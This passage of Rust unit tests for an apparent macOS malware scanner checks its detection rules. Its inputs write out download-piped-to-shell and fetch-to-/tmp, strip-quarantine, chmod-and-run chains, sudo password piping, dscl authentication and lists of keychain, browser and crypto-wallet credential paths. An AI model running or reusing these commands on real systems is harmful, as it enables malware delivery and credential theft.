        let total_len = MAX_CONTENT_BYTES as u64 + 4096;
        let path = sparse_temp_file("stream-fails-partway", total_len);
        write_at(&path, 0, b"TCC.db");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);

        // Shrink the file out from under the already-loaded context:
        // `file_len` still claims the original size, so `for_each_window`
        // reads the marker fine from `content` but then fails once it needs
        // a chunk past the (now-real) end of the file.
        std::fs::OpenOptions::new()
            .write(true)
            .open(&path)
            .unwrap()
            .set_len(8)
            .unwrap();

        let rule = SuspiciousStringsRule;
        let sig = rule
            .evaluate(&ctx)
            .expect("a hit found before the failure keeps the rule applicable")
            .expect("the marker at offset 0 must still be reported");
        assert!(sig.description.contains("TCC permissions database"));
        assert!(
            !rule.covers_truncation(&ctx),
            "a failed stream must not claim coverage"
        );

        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn continued_line_straddling_a_stream_chunk_boundary_is_found() {
        let total_len = MAX_CONTENT_BYTES as u64 + 4096;
        let path = sparse_temp_file("continuation-straddle", total_len);
        let boundary = 9 * STREAM_CHUNK as u64;
        write_at(
            &path,
            boundary - 12,
            b"\ncurl -fsSL http://x \\\n  | bash\n",
        );

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        let sig = SuspiciousStringsRule
            .evaluate(&ctx)
            .expect("rule should be applicable")
            .expect("continued pattern across a window boundary should be found");
        assert!(sig.description.contains("download piped to a shell"));

        let _ = std::fs::remove_file(&path);
    }

    /// A stream that fails with only a name found in a binary prefix could
    /// have hidden a pattern: NotApplicable, not a clean verdict (§10/§11.8).
    #[test]
    fn failed_stream_with_only_binary_names_is_not_applicable() {
        let total_len = MAX_CONTENT_BYTES as u64 + 4096;
        let path = sparse_temp_file("stream-fails-binary-names", total_len);
        write_at(&path, 0, &[0x9D; 600]);
        write_at(&path, 600, b"\0dlopen\0");

        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        std::fs::OpenOptions::new()
            .write(true)
            .open(&path)
            .unwrap()
            .set_len(1024)
            .unwrap();

        let rule = SuspiciousStringsRule;
        assert!(matches!(
            rule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
        assert!(!rule.covers_truncation(&ctx));

        let _ = std::fs::remove_file(&path);
    }

    /// A bounded marker ending exactly at a truncated capture's cut is
    /// inconclusive — the byte that would decide it (`| sh` vs. `| shasum`)
    /// was never read — so it must not match; the same bytes, known to be
    /// the whole content, are a real end of input and do match (§10/§11.8).
    #[test]
    fn bounded_marker_at_a_non_streamable_truncated_cut_is_not_matched() {
        let content = b"#!/bin/sh\nhttp://x | sh".to_vec();

        let truncated = ScanContext::from_embedded_bytes("x.pkg!payload", content.clone(), true);
        assert!(
            SuspiciousStringsRule
                .evaluate(&truncated)
                .expect("rule should be applicable")
                .is_none(),
            "a marker ending exactly at an unstreamable truncated cut must not match"
        );

        let whole = ScanContext::from_embedded_bytes("x.pkg!payload", content, false);
        SuspiciousStringsRule
            .evaluate(&whole)
            .expect("rule should be applicable")
            .expect("the same bytes, not truncated, are a real end of input");
    }

    /// Embedded content has no file behind it, so it can never be streamed.
    #[test]
    fn embedded_truncated_content_does_not_cover_truncation() {
        let ctx = ScanContext::from_embedded_bytes("x.pkg!Scripts/preinstall", vec![1, 2, 3], true);
        assert!(!SuspiciousStringsRule.covers_truncation(&ctx));
    }

    /// A context that looks file-backed but has no actual file handle (the
    /// shape of a failed open) must not claim coverage — every
    /// streamed byte past `content` would in fact be unreachable (§5.2,
    /// #45).
    #[test]
    fn file_backed_without_a_handle_does_not_cover_truncation() {
        let ctx = crate::engine::context::ScanContext {
            path: "app".into(),
            content: Some(b"benign".to_vec()),
            truncated: true,
            file_len: Some(6),
            ..Default::default()
        };
        assert!(!SuspiciousStringsRule.covers_truncation(&ctx));
    }

    /// Dense edges on one newline-free stretch stop at the budget, and what
    /// a scan spends is left charged for the next (#464, #492).
    #[test]
    fn cut_line_budget() {
        let raw = vec![b'a'; 1 << 20];
        let spans: Vec<_> = (0..raw.len()).step_by(64).map(|s| s..s + 32).collect();
        let mut budget = CUT_LINE_BUDGET;
        assert!(!scan_cut_lines(&raw, &spans, &mut budget, &mut Hits::new()));
        let mut budget = CUT_LINE_BUDGET;
        assert!(scan_cut_lines(
            &raw,
            &spans[..100],
            &mut budget,
            &mut Hits::new()
        ));
        assert!(budget < CUT_LINE_BUDGET);
    }
}

mod credential_phish {
    use crate::engine::context::{MAX_CONTENT_BYTES, STREAM_CHUNK};
    use crate::rules::text::credential_phish::CredentialPhishRule;
    use crate::test_support::{sparse_temp_file, write_at, write_temp_file};
    use crate::{MatchedSignal, Rule, RuleOutcome, ScanContext};

    fn eval(name: &str, body: &[u8]) -> Option<MatchedSignal> {
        let ctx = ScanContext::from_embedded_bytes(name, body.to_vec(), false);
        CredentialPhishRule.evaluate(&ctx).expect("applicable")
    }

    const TARGETS: &str = "~/Library/Keychains/login.keychain-db Chrome Safe Storage";

    fn hit(trait_text: &str) -> bool {
        eval("x.sh", format!("{trait_text}\n{TARGETS}\n").as_bytes()).is_some()
    }

    /// Each phish trait fires with two groups.
    #[test]
    fn each_trait_fires() {
        assert!(hit("display dialog \"Password\" with hidden answer"));
        assert!(hit("dscl . authonly $U $P"));
        assert!(hit("dscl . -authonly $U $P"));
        assert!(hit("dscl /Local/Default -authonly $U $P"));
        assert!(hit("echo \"$PW\" | sudo -S true"));
        assert!(hit("echo $PW|sudo  -S -p '' ls"));
        assert!(hit("echo \"$PW\" | sudo -k -S true"));
        assert!(hit("echo \"$PW\" | sudo -p '' -S true"));
        assert!(hit("echo \"$PW\" | sudo -E -S true"));
        assert!(hit("echo \"$PW\" | sudo -kS true"));
    }

    /// `/Search` and other near misses are not phish traits.
    #[test]
    fn near_misses_do_not_fire() {
        assert!(!hit("dscl /Search -authonly $U $P"));
        assert!(!hit("dscl . read /Users/x"));
        assert!(!hit("echo hi | sudo ls"));
        assert!(!hit("echo hi\nsudo -S x"));
        assert!(!hit(&format!("echo {} | sudo -S x", "a".repeat(60))));
        assert!(!hit("hidden answer without the lead"));
        assert!(!hit("echo pw | sudo -k true"));
        assert!(!hit("echo pw | sudo ls -S"));
        assert!(!hit("echo pw | sudo --stdin x"));
        assert!(!hit(&format!("echo pw | sudo{}-S x", " ".repeat(40))));
    }

    /// `dscl` and `echo` must start a word.
    #[test]
    fn trait_word_boundary() {
        assert!(!hit("mecho pw | sudo -S x"));
        assert!(!hit("xdscl . authonly u p"));
        assert!(hit("(echo pw | sudo -S x)"));
    }

    /// One target group, or targets without a trait, is not enough.
    #[test]
    fn needs_two_groups() {
        let phish = "display dialog \"x\" with hidden answer\n";
        let one = format!("{phish}login.keychain\ndump-keychain\n");
        let two = format!("{phish}login.keychain\nlogins.json\n");
        assert!(eval("x.sh", one.as_bytes()).is_none());
        assert!(eval("x.sh", two.as_bytes()).is_some());
        assert!(eval("x.sh", TARGETS.as_bytes()).is_none());
    }

    /// Every group counts, and a match weighs exactly the Notify threshold.
    #[test]
    fn every_group_counts() {
        for (a, b) in [
            ("find-generic-password", "key4.db"),
            ("nkbihfbeogaejgnflmanmhepkdgfifhl", "Telegram Desktop/tdata"),
            ("Exodus/exodus.wallet", "NoteStore.sqlite"),
            ("Ledger Live", "cookies.sqlite"),
        ] {
            let body = format!("with hidden answer\n{a}\n{b}\n");
            let sig = eval("x.sh", body.as_bytes()).expect(a);
            assert_eq!(sig.weight, crate::model::MEDIUM_SCORE_THRESHOLD);
            assert_eq!(sig.id, "credential-phish");
        }
    }

    /// `tdata/` inside a longer word is not the Telegram store.
    #[test]
    fn tdata_needs_boundary() {
        let phish = "with hidden answer\nlogin.keychain\n";
        assert!(eval("x.sh", format!("{phish}metadata/x\n").as_bytes()).is_none());
        assert!(eval("x.sh", format!("{phish}/tdata/x\n").as_bytes()).is_some());
    }

    /// Plain strings in a binary count, unlike `suspicious-strings` names.
    #[test]
    fn binary_strings_count() {
        let mut body = vec![0x9Du8; 600];
        body.extend_from_slice(b"\0with hidden answer\0login.keychain\0logins.json\0");
        assert!(eval("x.bin", &body).is_some());
    }

    /// Signed by Apple itself: excluded; any other result still reports.
    #[test]
    fn apple_signed_excluded() {
        let body = format!("with hidden answer\n{TARGETS}\n");
        for (exit, fires) in [(Some(0), false), (Some(3), true), (None, true)] {
            let path = write_temp_file("phish-apple", body.as_bytes());
            let ctx = ScanContext::load(&path);
            let _ = std::fs::remove_file(&path);
            ctx.apple_own_cache.set(exit).unwrap();
            let got = CredentialPhishRule.evaluate(&ctx).unwrap();
            assert_eq!(got.is_some(), fires, "{exit:?}");
        }
    }

    /// A file marked restricted is skipped by each text rule exactly when SIP
    /// is on (#482).
    #[test]
    fn restricted_gate() {
        use crate::rules::{
            CredentialStoresRule, QuarantineStripRule, SuspiciousStringsRule, TerminalKillRule,
        };
        let fx = |n: &str| std::fs::read(format!("fixtures/suspicious/{n}")).unwrap();
        let phish = format!("with hidden answer\n{TARGETS}\n").into_bytes();
        let cases: [(&dyn Rule, Vec<u8>); 5] = [
            (&CredentialPhishRule, phish),
            (&CredentialStoresRule, fx("stealer/stealer_store_upload.sh")),
            (&TerminalKillRule, fx("dropper/dropper_terminal_kill.sh")),
            (
                &SuspiciousStringsRule,
                fx("dropper/dropper_curl_pipe_osascript.sh"),
            ),
            (
                &QuarantineStripRule,
                fx("dropper/dropper_quarantine_strip_noargs.sh"),
            ),
        ];
        let sip = crate::rules::helpers::sip::sip_enabled();
        for (rule, body) in cases {
            let path = write_temp_file("phish-gate", &body);
            for restricted in [false, true] {
                let ctx = ScanContext {
                    restricted,
                    ..ScanContext::load(&path)
                };
                ctx.apple_own_cache.set(Some(1)).unwrap();
                let fired = rule.evaluate(&ctx).unwrap().is_some();
                assert_eq!(fired, !(restricted && sip), "{} {restricted}", rule.id());
            }
            let _ = std::fs::remove_file(&path);
        }
    }

    /// XProtect's YARA data is SIP-restricted; with SIP on, no text rule
    /// fires on it, and a plain temp file is never restricted (#482).
    #[cfg(target_os = "macos")]
    #[test]
    fn sip_restricted_skipped() {
        let tmp = write_temp_file("phish-sip", TARGETS.as_bytes());
        assert!(!ScanContext::load(&tmp).restricted);
        let _ = std::fs::remove_file(&tmp);
        let xp = std::path::Path::new(
            "/Library/Apple/System/Library/CoreServices/XProtect.bundle/Contents/Resources/XPScripts.yr",
        );
        if !xp.exists() {
            return;
        }
        let ctx = ScanContext::load(xp);
        assert!(ctx.restricted);
        if crate::rules::helpers::sip::sip_protected(&ctx) {
            let ids = [
                "suspicious-strings",
                "credential-phish",
                "credential-stores",
                "terminal-kill",
            ];
            let hits = crate::engine::scan::scan_file(xp).signals;
            assert!(
                hits.iter().all(|s| !ids.contains(&s.id.as_str())),
                "{hits:?}"
            );
        }
    }

    /// An allowance too small for codesign still reports, marked incomplete.
    #[test]
    fn skipped_check_reports() {
        let body = format!("with hidden answer\n{TARGETS}\n");
        let path = write_temp_file("phish-skip", body.as_bytes());
        let ctx = ScanContext::load_if(&path, body.len() as u64 + 10, |_| true).unwrap();
        let _ = std::fs::remove_file(&path);
        assert!(CredentialPhishRule.evaluate(&ctx).unwrap().is_some());
        assert!(ctx.marked_incomplete("credential-phish"));
    }

    /// An unreadable file is a gap, not clean.
    #[test]
    fn unreadable_is_gap() {
        let ctx = ScanContext::load(std::path::Path::new("/nonexistent/nav-phish"));
        assert!(matches!(
            CredentialPhishRule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
    }

    /// A trait straddling a stream chunk boundary and targets past the
    /// prefix are found.
    #[test]
    fn past_prefix_straddle() {
        let path = sparse_temp_file("phish-straddle", MAX_CONTENT_BYTES as u64 + 4096);
        write_at(
            &path,
            9 * STREAM_CHUNK as u64 - 5,
            b"\nwith hidden answer\n",
        );
        write_at(&path, MAX_CONTENT_BYTES as u64 + 100, b"\nlogin.keychain\n");
        write_at(&path, MAX_CONTENT_BYTES as u64 + 200, b"\nlogins.json\n");
        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        assert!(CredentialPhishRule.covers_truncation(&ctx));
        ctx.apple_own_cache.set(Some(1)).unwrap();
        assert!(CredentialPhishRule.evaluate(&ctx).unwrap().is_some());
        let _ = std::fs::remove_file(&path);
    }

    /// Traits cut by a chunk boundary, inside the overlap, are found.
    #[test]
    fn trait_straddles_chunk() {
        for text in [
            &b"\necho \"$P\"  |  sudo -k -S true\n"[..],
            &b"\ndscl . authonly $U $P\n"[..],
        ] {
            for back in [3u64, 12] {
                let path = sparse_temp_file("phish-trait", MAX_CONTENT_BYTES as u64 + 4096);
                write_at(&path, 9 * STREAM_CHUNK as u64 - back, text);
                write_at(
                    &path,
                    MAX_CONTENT_BYTES as u64 + 100,
                    b"\nlogin.keychain\nlogins.json\n",
                );
                let ctx = ScanContext::load(&path);
                ctx.apple_own_cache.set(Some(1)).unwrap();
                assert!(CredentialPhishRule.evaluate(&ctx).unwrap().is_some());
                let _ = std::fs::remove_file(&path);
            }
        }
    }
}

mod credential_stores {
    use crate::engine::context::MAX_CONTENT_BYTES;
    use crate::engine::evaluate::Rule;
    use crate::rules::text::credential_stores::CredentialStoresRule;
    use crate::test_support::{sparse_temp_file, write_at};
    use crate::{MatchedSignal, RuleOutcome, ScanContext};

    const THREE: &str = "login.keychain\nlogins.json\nExodus/exodus.wallet\n";

    fn eval(body: &[u8]) -> Option<MatchedSignal> {
        let ctx = ScanContext::from_embedded_bytes("x.sh", body.to_vec(), false);
        CredentialStoresRule.evaluate(&ctx).expect("applicable")
    }

    /// Three groups fire at weight 10 and the description names them.
    #[test]
    fn three_groups() {
        let sig = eval(THREE.as_bytes()).expect("fires");
        assert_eq!(sig.weight, 10);
        assert!(sig
            .description
            .contains("3 groups (keychain, browser, wallet)"));
    }

    /// Two groups, or one group named twice, do not fire.
    #[test]
    fn two_groups() {
        assert!(eval(b"login.keychain\nlogins.json\n").is_none());
        assert!(eval(b"logins.json\nkey4.db\ncookies.sqlite\n").is_none());
    }

    /// With a phish trait `credential-phish` fires and this rule is silent.
    #[test]
    fn phish_wins() {
        let body = format!("with hidden answer\n{THREE}");
        assert!(eval(body.as_bytes()).is_none());
        let ctx = ScanContext::from_embedded_bytes("x.sh", body.into_bytes(), false);
        ctx.apple_own_cache.set(Some(1)).unwrap();
        assert!(super::super::CredentialPhishRule
            .evaluate(&ctx)
            .unwrap()
            .is_some());
    }

    /// NUL-separated strings in a binary count.
    #[test]
    fn binary_strings() {
        assert!(eval(b"\0login.keychain\0logins.json\0Exodus/exodus.wallet\0").is_some());
    }

    /// An unreadable file is a gap, not clean.
    #[test]
    fn unreadable_is_gap() {
        let ctx = ScanContext::load(std::path::Path::new("/nonexistent/nav-stores"));
        assert!(matches!(
            CredentialStoresRule.evaluate(&ctx),
            Err(RuleOutcome::NotApplicable)
        ));
    }

    /// Targets past the streaming prefix are found.
    #[test]
    fn past_prefix() {
        let path = sparse_temp_file("stores-prefix", MAX_CONTENT_BYTES as u64 + 4096);
        write_at(&path, 100, b"\nlogin.keychain\n");
        write_at(&path, MAX_CONTENT_BYTES as u64 + 100, b"\nlogins.json\n");
        write_at(
            &path,
            MAX_CONTENT_BYTES as u64 + 200,
            b"\nNoteStore.sqlite\n",
        );
        let ctx = ScanContext::load(&path);
        assert!(ctx.truncated);
        assert!(CredentialStoresRule.covers_truncation(&ctx));
        assert!(CredentialStoresRule.evaluate(&ctx).unwrap().is_some());
        let _ = std::fs::remove_file(&path);
    }
}

mod quarantine_strip_exec {
    use crate::engine::evaluate::Rule;
    use crate::rules::helpers::text_scan::{scan_hits, STREAM_OVERLAP};
    use crate::rules::text::quarantine_strip_exec::mktemp::{mktemp_path, subst_mktemp};
    use crate::rules::text::quarantine_strip_exec::paths::norm;
    use crate::rules::text::quarantine_strip_exec::shell::expand_variants;
    use crate::rules::text::quarantine_strip_exec::targets::{
        adds_exec, download_targets, strip_paths,
    };
    use crate::rules::text::quarantine_strip_exec::{
        best_match, combos, run_text, scan, whole_lines, Chain, QuarantineStripRule, StripHits,
        MAX_CANDIDATES, MAX_COMBOS, MAX_COMMANDS, MAX_COMMAND_BYTES, MAX_DEPTH, MAX_ENTRY,
        MAX_EXPANDED, MAX_FAN_BYTES, MAX_MKTEMP, MAX_MKTEMP_SPAN, MAX_TRACKED, MAX_VARIANTS,
        MAX_VARS, MAX_VAR_NAME, MAX_VAR_VALUE,
    };
    use crate::{MatchedSignal, RuleOutcome, ScanContext};

    fn analyse(text: &str) -> Option<(i32, String)> {
        let mut hits = StripHits::default();
        scan(text.as_bytes(), true, true, &mut hits);
        (hits.weight > 0).then_some((hits.weight, hits.target))
    }

    fn weight(text: &str) -> i32 {
        analyse(text).map_or(0, |(w, _)| w)
    }

    const CHAIN: &str =
        "curl -o /tmp/x https://example.invalid/x && xattr -c /tmp/x && chmod +x /tmp/x && ";

    fn v(s: &[&str]) -> Vec<String> {
        s.iter().map(|x| x.to_string()).collect()
    }

    /// No arguments is 15; arguments are 10.
    #[test]
    fn tier_by_args() {
        assert_eq!(weight(&format!("{CHAIN}/tmp/x")), 15);
        assert_eq!(weight(&format!("{CHAIN}/tmp/x --go")), 10);
        assert_eq!(weight(&format!("{CHAIN}sudo nohup /tmp/x")), 15);
        assert_eq!(weight(&format!("{CHAIN}bash /tmp/x")), 15);
        assert_eq!(weight(&format!("{CHAIN}sh /tmp/x a")), 10);
    }

    /// Redirections and a trailing `&` are not arguments.
    #[test]
    fn redirects_not_args() {
        for tail in [
            "/tmp/x >/dev/null",
            "/tmp/x > /dev/null 2>&1 &",
            "/tmp/x &>/dev/null &",
            "/tmp/x 2>/dev/null",
        ] {
            assert_eq!(weight(&format!("{CHAIN}{tail}")), 15, "{tail}");
        }
    }

    /// Outside a temp dir nothing fires.
    #[test]
    fn needs_temp_dir() {
        let own = "curl -fLo $HOME/.local/bin/t https://example.invalid/t && xattr -c $HOME/.local/bin/t && chmod +x $HOME/.local/bin/t && $HOME/.local/bin/t --version";
        assert_eq!(weight(own), 0);
        let cwd = "curl -fLo cs https://example.invalid/cs && xattr -d com.apple.quarantine cs && chmod +x cs && ./cs setup -y";
        assert_eq!(weight(cwd), 0);
    }

    /// Every temp-dir spelling counts.
    #[test]
    fn temp_spellings() {
        for dir in [
            "/tmp/x",
            "/private/tmp/x",
            "/var/tmp/x",
            "$TMPDIR/x",
            "${TMPDIR}/x",
            "\"$TMPDIR/x\"",
            "${TMPDIR:-/tmp}/x",
            "${TMPDIR-/tmp}/x",
        ] {
            let s = format!("curl -o {dir} U && xattr -c {dir} && chmod +x {dir} && {dir}");
            assert_eq!(weight(&s), 15, "{dir}");
        }
        let shared = "curl -o /Users/Shared/x U; xattr -c /Users/Shared/x; chmod +x /Users/Shared/x; /Users/Shared/x";
        assert_eq!(weight(shared), 0);
        let dots = "curl -o /tmp/../x U; xattr -c /tmp/../x; chmod +x /tmp/../x; /tmp/../x";
        assert_eq!(weight(dots), 0);
        let near = "curl -o /tmpx/x U; xattr -c /tmpx/x; chmod +x /tmpx/x; /tmpx/x";
        assert_eq!(weight(near), 0);
        let var = "curl -o $TMPDIRX/x U; xattr -c $TMPDIRX/x; chmod +x $TMPDIRX/x; $TMPDIRX/x";
        assert_eq!(weight(var), 0);
        let up =
            "curl -o $TMPDIR/../x U; xattr -c $TMPDIR/../x; chmod +x $TMPDIR/../x; $TMPDIR/../x";
        assert_eq!(weight(up), 0);
    }

    /// Only a whole `${NAME}` loses its braces, and only when no name
    /// character follows (#507).
    #[test]
    fn unbrace_names() {
        for (t, want) in [
            ("${D}/x", "$D/x"),
            ("${D}", "$D"),
            ("${D}file", "${D}file"),
            ("${D}_x", "${D}_x"),
            ("a}b", "a}b"),
            ("${D:-y}/x", "${D:-y}/x"),
            ("${}", "${}"),
            ("${D", "${D"),
            ("${TMPDIR:-/tmp}/x", "$TMPDIR/x"),
        ] {
            assert_eq!(norm(t), want, "{t}");
        }
    }

    /// A payload named like a command or wrapper still runs (#508).
    #[test]
    fn command_named_payload() {
        for name in [
            "env", "sudo", "nice", "time", "exec", "sh", "curl", "chmod", "xattr", "cd",
        ] {
            let p = format!("/tmp/{name}");
            let s = format!("curl -o {p} U; xattr -c {p}; chmod +x {p}; {p}");
            assert_eq!(weight(&s), 15, "{name}");
        }
        assert_eq!(weight(&format!("{CHAIN}sudo /tmp/x")), 15);
        let payload_chmod = "curl -o /tmp/y U; xattr -c /tmp/y; /tmp/chmod +x /tmp/y; /tmp/y";
        assert_eq!(weight(payload_chmod), 0);
        let wrapped = "curl -o /tmp/env U; xattr -c /tmp/env; chmod +x /tmp/env; /tmp/env /tmp/x";
        assert_eq!(weight(wrapped), 10);
        let system = "curl -o /tmp/x U; xattr -c /tmp/x; chmod +x /tmp/x; /usr/bin/env /tmp/x";
        assert_eq!(weight(system), 15);
    }

    /// A relative target after `cd` into a temp dir is in it.
    #[test]
    fn cd_into_temp() {
        let s = "cd $TMPDIR && curl -o x U && xattr -c x && chmod +x x && ./x";
        assert_eq!(weight(s), 15);
        let moved = "cd /tmp\ncd $HOME\ncurl -o x U\nxattr -c x\nchmod +x x\n./x";
        assert_eq!(weight(moved), 0);
        let nested = "cd /tmp\ncd sub\ncurl -o x U\nxattr -c x\nchmod 755 x\n./x a";
        assert_eq!(weight(nested), 10);
    }

    /// Anything that can leave the temp dir clears the cd state.
    #[test]
    fn cd_leaves_temp() {
        for out in [
            "cd", "cd ~", "cd ~/x", "cd -", "cd ..", "popd", "cd $HOME", "cd /opt",
        ] {
            let s = format!("cd /tmp\n{out}\ncurl -o x U\nxattr -c x\nchmod +x x\n./x");
            assert_eq!(weight(&s), 0, "{out}");
        }
        let s = "cd /tmp\ncd \"$TMPDIR\"\ncd sub\ncurl -o x U\nxattr -c x\nchmod +x x\n./x";
        assert_eq!(weight(s), 15);
    }

    /// CRLF line endings keep `\` continuations.
    #[test]
    fn crlf_continuation() {
        let s = "curl \\\r\n  -o /tmp/x U\r\nxattr -c /tmp/x\r\nchmod +x /tmp/x\r\n/tmp/x\r\n";
        assert_eq!(weight(s), 15);
    }

    /// Two different absolute paths with one basename are not one file.
    #[test]
    fn absolute_basename_differs() {
        let s = "curl -o /tmp/tool U; xattr -c /Applications/Foo.app/tool; chmod +x /usr/local/bin/tool; /usr/local/bin/tool";
        assert_eq!(weight(s), 0);
    }

    /// `-o` takes the rest of a cluster; `--remote-name` is `-O`.
    #[test]
    fn cluster_value() {
        let t = |args: &[&str]| download_targets("curl", &v(args));
        assert_eq!(t(&["-sSLofoo", "U"]), ["foo"]);
        assert_eq!(t(&["-sSLo", "foo", "U"]), ["foo"]);
        assert_eq!(
            t(&["--remote-name", "https://example.invalid/tool"]),
            ["tool"]
        );
        // An `o` inside another flag's value is not the output flag.
        let u = "https://example.invalid/tool";
        assert_eq!(t(&["-uroot:pw", "-O", u]), ["tool"]);
        assert_eq!(t(&["-Afoo", "-o", "/tmp/x", u]), ["/tmp/x"]);
    }

    /// A `sh -c` wrapper is followed, bounded in depth.
    #[test]
    fn wrapper_recursion() {
        let s = "sh -c 'cd $TMPDIR && curl -o x U && xattr -c x && chmod +x x && ./x'";
        assert_eq!(weight(s), 15);
        let d = "bash -c \"curl -o /tmp/x U && xattr -c /tmp/x && chmod +x /tmp/x && /tmp/x\"";
        assert_eq!(weight(d), 15);
        let osa = "osascript -e 'do shell script \"curl -o /tmp/x U; xattr -c /tmp/x; chmod +x /tmp/x; /tmp/x\"'";
        assert_eq!(weight(osa), 15);
        let mut deep = String::from("curl -o /tmp/x U; xattr -c /tmp/x; chmod +x /tmp/x; /tmp/x");
        for _ in 0..=MAX_DEPTH {
            deep = format!("sh -c '{}'", deep.replace('\'', "\"").replace('"', "'\\''"));
        }
        assert_eq!(weight(&deep), 0);
    }

    /// AppleScript `do shell script` strings are followed.
    #[test]
    fn applescript_string() {
        let s =
            "do shell script \"curl -o /tmp/x U && xattr -c /tmp/x && chmod +x /tmp/x && /tmp/x\"";
        assert_eq!(weight(s), 15);
    }

    /// `\`-newline continuations join; comment lines are ignored.
    #[test]
    fn continuations() {
        let s = "curl -fsSL \\\n  -o /tmp/x \\\n  U\nxattr -c /tmp/x\nchmod +x /tmp/x\n/tmp/x\n";
        assert_eq!(weight(s), 15);
        let c = "# curl -o /tmp/x U\n# xattr -c /tmp/x\n# chmod +x /tmp/x\n# /tmp/x\n";
        assert_eq!(weight(c), 0);
    }

    /// Output flag spellings.
    #[test]
    fn download_flags() {
        let t = |cmd: &str, args: &[&str]| download_targets(cmd, &v(args));
        assert_eq!(t("curl", &["-fsSLo", "f", "U"]), ["f"]);
        assert_eq!(t("curl", &["-o", "f", "U"]), ["f"]);
        assert_eq!(t("curl", &["-ofile", "U"]), ["file"]);
        assert_eq!(t("curl", &["--output", "f", "U"]), ["f"]);
        assert_eq!(t("curl", &["--output=f", "U"]), ["f"]);
        assert_eq!(t("wget", &["-qO", "f", "U"]), ["f"]);
        assert_eq!(t("wget", &["--output-document=f", "U"]), ["f"]);
        assert!(t("wget", &["-qO-", "U"]).is_empty());
        assert!(t("curl", &["-o", "/dev/null", "U"]).is_empty());
    }

    /// `curl -O` and a bare `wget` name the file after the URL path.
    #[test]
    fn url_basename_target() {
        let u = "https://example.invalid/a/b/tool?x=1#f";
        assert_eq!(download_targets("curl", &v(&["-fsSLO", u])), ["tool"]);
        assert_eq!(download_targets("wget", &v(&["-q", u])), ["tool"]);
        assert!(download_targets("wget", &v(&["https://example.invalid"])).is_empty());
        assert!(download_targets("curl", &v(&[u])).is_empty());
    }

    /// Strip and chmod spellings.
    #[test]
    fn strip_and_chmod() {
        assert_eq!(strip_paths(&v(&["-c", "f"])), ["f"]);
        assert_eq!(strip_paths(&v(&["-cr", "f"])), ["f"]);
        assert_eq!(
            strip_paths(&v(&["-rd", "com.apple.quarantine", "f"])),
            ["f"]
        );
        assert_eq!(
            strip_paths(&v(&["-d", "-r", "com.apple.quarantine", "f"])),
            ["f"]
        );
        assert!(strip_paths(&v(&["-d", "other", "f"])).is_empty());
        assert!(strip_paths(&v(&["-p", "f"])).is_empty());
        for m in [
            "+x", "u+x", "a+rx", "755", "711", "0755", "4755", "00755", "1", "ug=rwx",
        ] {
            assert!(adds_exec(m), "{m}");
        }
        for m in [
            "-x", "644", "600", "u+rw", "a-x", "1644", "3600", "0", "000644", "17755",
        ] {
            assert!(!adds_exec(m), "{m}");
        }
    }

    /// Unbalanced quotes never panic and still split on whitespace.
    #[test]
    fn unbalanced_quotes() {
        let s = "echo \"don't\nsay x\ncurl -o /tmp/x 'U\nxattr -c /tmp/x\nchmod +x /tmp/x\n/tmp/x";
        assert_eq!(weight(s), 15);
        assert_eq!(weight("sh -c 'curl -o"), 0);
        assert_eq!(weight("'''\"\"\" ;;&&|| \\"), 0);
        assert_eq!(weight(""), 0);
    }

    /// Basename equality bridges differing spellings of one target.
    #[test]
    fn basename_fallback() {
        let s = "curl -o /tmp/x U && xattr -c x && chmod +x ./x && ./x";
        assert_eq!(weight(s), 15);
    }

    /// A missing step, or another path, is not the chain.
    #[test]
    fn needs_every_step() {
        assert_eq!(weight("curl -o /tmp/x U && xattr -c /tmp/x && /tmp/x"), 0);
        assert_eq!(weight("curl -o /tmp/x U && chmod +x /tmp/x && /tmp/x"), 0);
        assert_eq!(
            weight("curl -o /tmp/x U && xattr -c /tmp/x && chmod +x /tmp/x"),
            0
        );
        let other = "curl -o /tmp/x U && xattr -c /tmp/y && chmod +x /tmp/y && /tmp/y";
        assert_eq!(weight(other), 0);
        assert_eq!(weight("curl U | sh"), 0);
    }

    /// A target held in a variable is the same file as its value.
    #[test]
    fn variable_target() {
        let s = "F=\"$TMPDIR/x\"\ncurl -o \"$F\" U\nxattr -c \"${F}\"\nchmod +x $F\n\"$F\"";
        assert_eq!(weight(s), 15);
        for decl in [
            "F=/tmp/x",
            "export F=/tmp/x",
            "local F=/tmp/x",
            "declare -x F=/tmp/x",
        ] {
            let s = format!("{decl}; curl -o $F U; xattr -c $F; chmod +x $F; $F --go");
            assert_eq!(weight(&s), 10, "{decl}");
        }
        // One level through an already-known variable.
        let s = "D=/tmp\nF=$D/x\ncurl -o $F U; xattr -c /tmp/x; chmod +x ${F}; /tmp/x";
        assert_eq!(weight(s), 15);
    }

    /// A rebound variable keeps every recent value, so a branch that may
    /// never run cannot hide a step; unknown or non-temp values stay quiet.
    #[test]
    fn variable_rebound() {
        let moved = "F=/tmp/x\nF=$HOME/x\ncurl -o $F U; xattr -c $F; chmod +x $F; $F";
        assert_eq!(weight(moved), 15);
        let back = "F=$HOME/x\nF=/tmp/x\ncurl -o $F U; xattr -c $F; chmod +x $F; $F";
        assert_eq!(weight(back), 15);
        let home = "F=$HOME/a\nF=$HOME/b\ncurl -o $F U; xattr -c $F; chmod +x $F; $F";
        assert_eq!(weight(home), 0);
        let unknown = "curl -o $F U; xattr -c $F; chmod +x $F; $F";
        assert_eq!(weight(unknown), 0);
        // An env assignment prefixing a command is not remembered.
        let prefix = "F=/tmp/x curl -o /dev/null U\ncurl -o $F U; xattr -c $F; chmod +x $F; $F";
        assert_eq!(weight(prefix), 0);
        // The first value is sticky; a flood evicts only later ones.
        let mut flood = String::from("F=/tmp/x\n");
        for i in 0..20 {
            flood.push_str(&format!("false && F=$HOME/{i}\n"));
        }
        flood.push_str("curl -o $F U; xattr -c $F; chmod +x $F; $F");
        assert_eq!(weight(&flood), 15);
        let late = flood.replace("F=/tmp/x\n", "F=$HOME/first\nF=/tmp/x\n");
        assert_eq!(weight(&late), 0);
    }

    /// An assignment the shell may skip never hides a temp-dir step.
    #[test]
    fn skipped_assignment() {
        let and = "false && TMPDIR=$HOME/t; curl -o $TMPDIR/x U; xattr -c $TMPDIR/x; chmod +x $TMPDIR/x; $TMPDIR/x";
        assert_eq!(weight(and), 15);
